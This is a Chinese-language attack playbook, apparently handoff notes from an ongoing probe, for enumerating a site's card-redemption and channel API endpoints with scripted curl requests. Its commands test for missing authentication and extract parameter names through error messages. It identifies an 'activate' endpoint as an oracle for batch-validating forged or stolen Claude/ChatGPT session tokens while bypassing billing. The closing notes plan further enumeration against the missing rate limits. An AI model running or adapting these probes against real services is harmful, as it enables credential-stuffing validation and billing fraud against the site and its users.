## 判据与打法（只读，串行 ≥3s，curl --noproxy '*'）

### 步骤 1：建「路由不存在」基线
```bash
curl -sk --noproxy '*' -A "$UA" https://<target>/api/__probe_notexist_zzz -o base.body \
  -w '%{http_code} %{size_download}\n'; md5sum base.body
# 典型：404 8361  md5=221ecf2e0082  (Next.js 404 页)
```
后续凡同 md5 即判「该端点未实现」，不要把它当鉴权或业务响应。

### 步骤 2：全族空体打一遍，按「四态」分档
```bash
for p in /api/channel/86claude/check /api/channel/86claude/refresh /api/channel/86claude/activate \
         /api/channel/beiy/validate /api/channel/zcard/card-detail /api/channel/self/status \
         /api/cards/use /api/cards/status /api/generate-payment-link /api/cancel-subscription ; do
  curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{}' \
       "https://<target>$p" -w ' [%{http_code} %{size_download}]\n'; sleep 3
done
```
判读：
- **401/403** → 有鉴权中间件，收口
- **400 + {"...":"缺少 xxx 参数"}** → 零鉴权进业务层，且参数名被逐字段泄露（cdkey / cardCode / card_keys / card_key / taskId / accessToken / code+session）
- **200 但体内 code=400** → 状态码与业务码分层不一致（cf-ai/query 即此形态），别被 200 骗过
- **20s 零字节零响应头** → 疑 SSE/长连接，换 `-N --max-time 60` 再判，不要直接当不存在

### 步骤 3：逐字段推进（核心技巧）
按错误信息**一个字段一个字段**补，直到进入下一层：
```
{} → {"error":"缺少 code 字段"}
{"code":"ZCARD-PROBE-9F3A1"} → {"error":"缺少 session 字段"}   ← code 已通过第一层
```
这一步能证明「无任何身份校验，仅做字段存在性校验」，同时摸清完整入参结构。

### 步骤 4：activate 类接口的上游代理判定（最值钱）
```bash
curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' \
  -d '{"cdkey":"ZCARD-PROBE-9F3A1","fa":"1","session_info":"sk-ant-sid01-PROBE-AAAAAAAA","uid":"org-probe-0001"}' \
  https://<target>/api/channel/86claude/activate -w ' [%{http_code}]\n'
# 实测：502 {"success":false,"code":"server.network_error","msg":"请求失败，请稍后再试","data":""}
```
关键判断：**伪造 cdkey 没有被本地拒绝**，服务端直接拿任意伪造 session_info 向上游发起真实请求，
拿到上游/网络结果后才把 server.network_error 原样透传 ⇒ 该接口是
「零计费、零鉴权的上游凭据校验 oracle」，可用来批量验证 Claude/ChatGPT 类 session 是否有效，
且绕过了兑换码计费。

### 四态归档口径
| 态 | 特征 | 本例结果 |
|---|---|---|
| 查库单态 | 任意 code 都返回同一「无效/不存在」 | 0 个 |
| 桩化恒真 | 任意 code 返回「成功/已使用/激活成功」 | 0 个 |
| 参数校验 | 400 + 「缺少 xxx 参数」 | 13 个 |
| 鉴权拦截 | 401/403 | **0 个** |

### 交接给下一轮的点
- cards/use 第三层（code + 非空 session）是否回「已使用」未测
- 全族无 RateLimit 响应头 → 与「兑换码接口限流分裂」同族模式吻合，枚举面待判
- 3 个 GET 端点（zorecharge/session、zcard/query、zcard/verify）20s 挂起，换 -N 流式读取重试